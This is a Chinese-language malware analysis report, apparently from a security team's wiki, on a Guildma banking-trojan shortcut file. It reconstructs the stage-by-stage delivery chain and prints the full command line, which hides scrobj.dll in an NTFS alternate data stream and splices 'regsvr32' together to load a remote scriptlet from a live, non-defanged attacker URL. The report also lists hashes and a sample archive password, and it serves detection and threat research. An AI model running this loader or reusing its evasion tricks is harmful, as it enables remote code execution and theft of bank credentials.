# [sample] WinLNK_Guildma_2026MixedCaseLnk_112d8708（Guildma 银行木马关联混排大小写后缀 `.lNk` 快捷方式：NTFS 备用数据流写入与变量拼接 `regsvr32` 远程 Scriptlet 加载器）

* **攻击类型**：其他用户行为诱骗（Windows ShellLink 混排大小写与隐藏路径投递 / NTFS ADS + `regsvr32` Scriptlet 加载） · 利用混合大小写 `.lNk` 文件名绕过粗糙网关扩展名过滤，双击后以 `ShowCommand=7` 最小化执行 `CMd.exe`，将通配匹配文件写入 `%temp%\x7BrSo.jpg:mS5Al` NTFS 备用数据流，并通过 `for` 变量拼接还原 `regsvr32` 加载远程 SCT Scriptlet
* **活跃时间与地区**：2026-11-05 首次捕获（原档案记录的 MalwareBazaar 收录时间；LNK 二进制头部创建时间、访问时间与修改时间均置零） · 归档标签关联拉丁美洲银行木马谱系（面向 Windows 桌面终端） · 样本文件体积 `1,400` 字节（其中 ShellLink 结构 `376` 字节，尾部附加 `1,024` 字节高熵非零数据）；原档案未披露具体感染数量与涉案金额
* **涉事软件与样本**：
  * **交付文件名与平台**：原档案记录的 MalwareBazaar 原始交付文件名为 `0385072566765651364.lNk`（平台：Windows ShellLink `.lnk`；本地二进制内无 `Description` 或 `IconLocation` 字段，不含任何假密码框或网银覆盖层 UI 字节）
  * **恶意家族**：`Guildma-Banker`（归档及谱系标签归类为拉美银行木马 `Guildma`；本地实样为第一阶段 LNK 远程 Scriptlet 投递器，最终网银覆盖载荷位于未随本单包落盘的远端地址）
  * **外联与 Scriptlet 端点（已去活）**：`hxxps://stritil634[.]instrumentosaxofone[.]cfd/?4/_x`
  * **本地临时落盘载体**：`%temp%\x7BrSo.jpg:mS5Al`（NTFS Alternate Data Stream，备用数据流）
  * **SHA-256**：`112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Guildma-Banker_112d870878ff_112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Guildma-Banker_112d870878ff5037.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：数字编号与混排扩展名 `.lNk` 投递

* **行为序列与强迫交互**：
  1. 攻击者面向接收端投递名为 `0385072566765651364.lNk` 的恶意快捷方式（据原档案收录元数据，该数字流水号风格用于贴合拉美电子票据/银行单据附件场景；本地磁盘落盘文件名已标准化为 SHA-256 哈希）。
  2. 文件扩展名刻意采用大小写混排的 `.lNk`，用于规避仅对全小写 `.lnk` 或全大写 `.LNK` 做简单字符串匹配的邮件网关、压缩包过滤规则或策略白黑名单。
  3. 快捷方式二进制头部刻意将三个 `FILETIME` 时间戳（创建、访问、写入）全部清零，并在 `376` 字节标准 ShellLink 结构之后附加 `1,024` 字节高熵字节序列（其中 `1,019` 字节非零），凑整至 `1,400` 字节以改变文件哈希与熵分布。
* **真实诱骗原话 / 界面文案**：

> **【原文披露之投递文件名】**
> * 原档案记录交付文件名：`"0385072566765651364.lNk"`（纯数字单据编号风格命名配合大小写混排 `.lNk` 后缀；样本内 `Description` 与 `IconLocation` 均未设置）

#### 阶段 2：最小化调用大小写混排系统命令行 `/D /C`

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，ShellLink 头部的 `ShowCommand=7`（`SW_SHOWMINNOACTIVE`）控制窗口以最小化非激活方式启动，避免弹出显眼黑框引起用户中止操作。
  2. 快捷方式 `IDList` 指向 `C:\Windows\SyStem32\CMd.exe`，且 `WorkingDir` 设为 `C:\Windows\SyStem32`；路径与可执行文件名均刻意采用 `SyStem32`、`CMd.exe` 混排大小写，对抗基于精确大小写字符串匹配的命令行规则。
  3. 命令行参数以 `/D/C` 开头，其中 `/D` 禁用注册表中的 `AutoRun` 命令干扰，`/C` 执行后续单行复合指令后立即退出父进程。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（全程静默调用系统命令解释器）。

#### 阶段 3：通配符提取组件至图片载体 NTFS 备用数据流（ADS）

* **行为序列与强迫交互**：
  1. 在工作目录 `C:\Windows\SyStem32`（或解析后同目录上下文）下，命令首先执行 `type s*crO*J.* > %temp%\x7BrSo.jpg:mS5Al`。
  2. 该通配符 `s*crO*J.*` 可直接匹配 `SyStem32` 下的 Windows 脚本组件运行时 `scrobj.dll`（大小写不敏感通配匹配 `s` + `crO` + `b` + `J` + `.*`）或同级伴随文件，利用 `type` 重定向将其完整字节复制并隐藏写入 `%temp%\x7BrSo.jpg` 的 NTFS 备用数据流 `:mS5Al` 中。
  3. 通过将系统脚本组件 DLL 克隆至伪装成 `.jpg` 图片路径的 NTFS 备用数据流中，攻击者避免了直接在命令行参数中明文传递 `scrobj.dll` 或向磁盘显式释放 `.dll` 可执行文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：双重 `for` 循环拼接 `regsvr32` 加载远端 Scriptlet

* **行为序列与强迫交互**：
  1. 在 `&&` 连接的下一段指令中，攻击者使用嵌套的 `cmd` `for` 循环在运行时动态拼接命令关键字：`for %H in (reg) do for %V in (vr3) do start %HS%V2 ...`，在命令行解析时将 `%H`（`reg`）、固定字符 `S`、`%V`（`vr3`）与固定字符 `2` 组合还原为 `regSvr32`。
  2. 随后通过 `start regSvr32 /s /u /i:HTTPS://stritil634.instrumentosaxofone.cfd/?4/_x %temp%\\x7BrSo.jpg:mS5Al` 启动静默（`/s`）反注册（`/u`）并附带安装参数（`/i:<URL>`）的 COM Scriptlet 远程加载链（Squiblydoo 技术变体），以 NTFS ADS `:mS5Al` 充当脚本对象宿主 DLL。
  3. 本本地 `.lnk` 样本本身仅完成至远端 Scriptlet 拉取，不包含本地网银覆盖窗口或密码输入框；若远端服务存活，二阶段载荷将进一步拉取网银劫持模块（远端 `.sct` 内容未随本单包样本落盘）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink 结构字段与混排命令行实证**：
  * 本地 `.lnk` 样本全长 `1,400` 字节，静态头部解析确认 `LinkFlags = 0x131`（包含 `HasLinkTargetIDList`、`HasWorkingDir`、`HasArguments`、`ForceNoLinkInfo`，未设置 `HasName`、`HasIconLocation` 与 `IsUnicode`），`ShowCommand = 7`（`SW_SHOWMINNOACTIVE`），`WorkingDir = C:\Windows\SyStem32`，`IDList` 目标为 `C:\Windows\SyStem32\CMd.exe`。
  * 有效结构终结于偏移 `376` 字节，随后附带 `1,024` 字节高熵非零填充（前 16 字节：`f60dcaf503fdf490f94e037c7eae06dd`）。
  * 命令行通过通配符拷贝、NTFS ADS 隐藏与 `for` 循环字符串切片完整规避明文 `regsvr32` 与 `scrobj.dll` 关键字扫描：
```bat
C:\Windows\SyStem32\CMd.exe /D/C "type s*crO*J.* > %temp%\x7BrSo.jpg:mS5Al && for %H in (reg) do for %V in (vr3) do start %HS%V2 /s /u /i:HTTPS://stritil634.instrumentosaxofone.cfd/?4/_x %temp%\\x7BrSo.jpg:mS5Al"
```
* **静态可证实边界**：
  * 本地字节可 100% 证实 `.lnk -> CMd.exe -> NTFS ADS (:mS5Al) -> 变量拼接 regsvr32 -> HTTPS 远程 Scriptlet` 投递链；但样本自身不含本地 UI 文本、巴西电子票据正文或网银覆盖层代码，远端 `stritil634[.]instrumentosaxofone[.]cfd` 托管载荷亦不在本地归档内，故 `Guildma-Banker` 家族归属依据外部情报池标注而非 LNK 内部载荷字节。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于本地归档实样二进制静态逆向与原样本档案整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b/](https://bazaar.abuse.ch/sample/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b/)（来源池：`MalwareBazaar_Live`；原档案记录原始文件名 `0385072566765651364.lNk`）
  * **SHA-256**：`112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Guildma-Banker_112d870878ff_112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Guildma-Banker_112d870878ff5037.lnk`
  * **关联本地历史归档路径**：[112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/112d870878ff5037/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.lnk)；[112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/112d870878ff503724c46bc8fe46bae27defcf70ae0a9dcf47cfd083eaea497b.zip)（解压密码：`infected`）
